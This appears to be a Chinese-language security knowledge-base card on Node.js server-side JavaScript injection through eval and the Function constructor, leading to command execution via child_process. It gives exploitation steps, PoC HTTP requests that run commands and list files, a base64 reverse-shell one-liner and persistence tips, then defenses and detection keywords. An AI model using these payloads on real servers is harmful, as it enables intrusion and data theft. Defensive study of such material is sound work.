---
id: web-nodejs-ssji-eval-function-command-execution
title: Node.js SSJI 代码注入：可控输入进入 eval 或 Function 构造器，经 child_process 执行命令
type: scenario
domain: web
path: web/nodejs
technique: nodejs-ssji-eval-function-command-execution
aliases:
- 服务端 JS 注入
- SSJI
- eval 代码注入
- Function 构造器 RCE
- Node.js 命令执行
tags:
- nodejs
- ssji
- eval
- function
- child-process
- code-injection
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V804
  verified_at: '2026-11-15T06:09:49+08:00'
  notes: 已对照原文全文与 7 张图片核对：eval/Function 示例、child_process exec/execFile/spawn/fork、process.mainModule.require 与 _load、fs 读写、反弹 shell base64、函数作用域无 require 均与原文一致。原文把 Node setTimeout/setInterval 列为注入 sink 属错误（示例也是固定箭头函数），卡片在边界中纠正为 Node 定时器只接受函数，该修正经 Node v20 语义确认。未验证点：卡片为通用 SSJI 综述，未复跑面向目标的 PoC；frontmatter 无 sources/source_url；原文未写版本区间，未设 affected_versions。
---

## 一句话结论

当 Node.js 服务端把用户可控字符串交给 `eval()`，或者用 `Function()` 构造器把用户输入编译成函数体时，攻击者提交的 JavaScript 会在服务端进程内执行；该进程拥有完整 Node.js 能力，可用 `process.mainModule.require('child_process')` 加载 child_process 执行系统命令、用 fs 读写文件或反弹 shell。

## 原理

- `eval(str)` 在当前作用域把字符串当代码求值，因此能访问局部变量（req/res 等）与全局对象；`Function(args..., body)` 把字符串编译成函数，执行时处于全局作用域，拿不到局部变量，但可以直接访问 `global`/`process`。
- 用户输入进入这两个 sink，等价于把代码执行权交给攻击者。服务端没有浏览器的 CSP 限制，`process` 对象直接可用，`process.mainModule.require('child_process')` 即可加载命令执行模块。
- `child_process` 的出口：`exec()` 起 shell 执行命令并带回调、`execFile()` 执行可执行文件、`spawn()`（需 `{shell:true}` 才能按 shell 命令解析）、`fork()` 执行 JS 文件；`exec`/`execFile` 支持 timeout。
- 在 `Function` 构造出的函数体内没有 `require` 这个变量（它只在 CommonJS 模块包装函数的作用域里），所以常改用 `global.process.mainModule.require('child_process')` 或 `global.process.mainModule.constructor._load('child_process')`，效果等同 `Module._load`。
- `fs` 模块提供 `readdirSync`/`readFileSync`/`writeFileSync`/`rmdirSync` 等同步方法，在命令无回显时可直接读写文件、列目录。
- 为什么成立：`eval`/`Function` 的语义就是执行字符串代码；如果没有把它们从数据流中移除，任何基于黑名单的防护都可以用拼接、编码、构造函数链等等价写法绕过。

## 触发条件

- 源码把 `req.query`、`req.body`、请求头等用户输入直接传给 `eval` 或 `Function`（包括 `new Function(userInput)`、`Function('return ' + userInput)()`）。
- 服务端运行在 Node.js，进程具备 child_process/fs 能力（默认具备）。
- 没有真正的隔离运行时；若在 vm/vm2 沙箱内执行，需先完成沙箱逃逸。

## 利用步骤

1. 探测执行上下文：传入 `1+1` 或 `res.end('x')`，观察响应与报错；能访问 `res`/`req` 说明是 `eval`，只能访问全局对象则更像 `Function`。
2. 命令执行：`require('child_process').execSync('id')`；无 `require` 时用 `global.process.mainModule.require('child_process').execSync('id')`。
3. 回显：把命令输出拼进响应（如 `res.end(...toString())`）；无回显则写文件或用 DNS/HTTP 外带。
4. 反弹 shell：`require('child_process').exec('echo <base64>|base64 -d|bash')`，注意 Base64 中的 `+` 在 URL 中要编码为 `%2B`。
5. 权限维持与横向：用 fs 读写配置/密钥，或写入计划任务、启动脚本（受运行用户权限限制）。

## PoC

```http
GET /?a=res.end(require('fs').readdirSync('.').toString()) HTTP/1.1
Host: target
```

```http
GET /?a=res.end(global.process.mainModule.constructor._load('child_process').execSync('id').toString()) HTTP/1.1
Host: target
```

```js
// 反弹 shell 载荷（在 eval 上下文中）
require('child_process').exec('echo <base64>|base64 -d|bash')
```

## 变体与关联

- 变体：无 `require` 时用 `process.mainModule.constructor._load`、`global.process.mainModule.require`；也可用 `this.constructor.constructor('return process')()` 一类构造函数链取回全局。
- 边界：浏览器端的 `setTimeout('code', t)` 会执行字符串，但 Node.js 的定时器要求第一个参数必须是函数（Node v20 传字符串直接抛 TypeError），不能把 Node 的 `setTimeout` 当作 SSJI sink；只有应用自己用 `new Function` 包装用户输入时才有同类风险。
- 关联：[[web-nodejs-eval-jsfuck-char-whitelist-rce]]（字符白名单下用 JSFuck 构造任意代码）、[[web-nodejs-js-keyword-regex-string-construction-bypass]]（关键字黑名单的等价字符串构造）、[[web-nodejs-expression-blacklist-string-concat-process-env]]（表达式黑名单 + constructor 取 globalThis）、[[binary-pwn-sandbox-escape-nodejs-vm-constructor-constructor]]（vm 沙箱逃逸后同样落到 child_process）。
- 关联：[[web-nodejs-child-process-exec-keyword-waf-spawn-bypass]]（命令执行出口被关键字 WAF 拦截时换 spawn 等 API）。

## 检测与防御

- 防御：禁止把用户输入传给 `eval`/`Function`/`new Function`；需要动态求值时改用 `JSON.parse`、专用表达式解释器配合 AST 白名单，或把执行放进真正隔离的运行时（注意 `vm` 不是安全边界，vm2 历史漏洞很多）。
- 防御：对第三方依赖做动态代码执行审计；生产环境限制 Node 进程权限（非 root、只读文件系统、最小网络出口）。
- 检测：代码审计搜索 `eval(`、`new Function`、`Function(`；运行时监控 `child_process` 调用、异常子进程与出站连接；WAF 对 `child_process`、`constructor`、`execSync` 等关键字告警（仅辅助，可被绕过）。
- 认识边界：字符/关键字黑名单不是安全边界，只有消除动态执行或使用可信隔离才能根治。
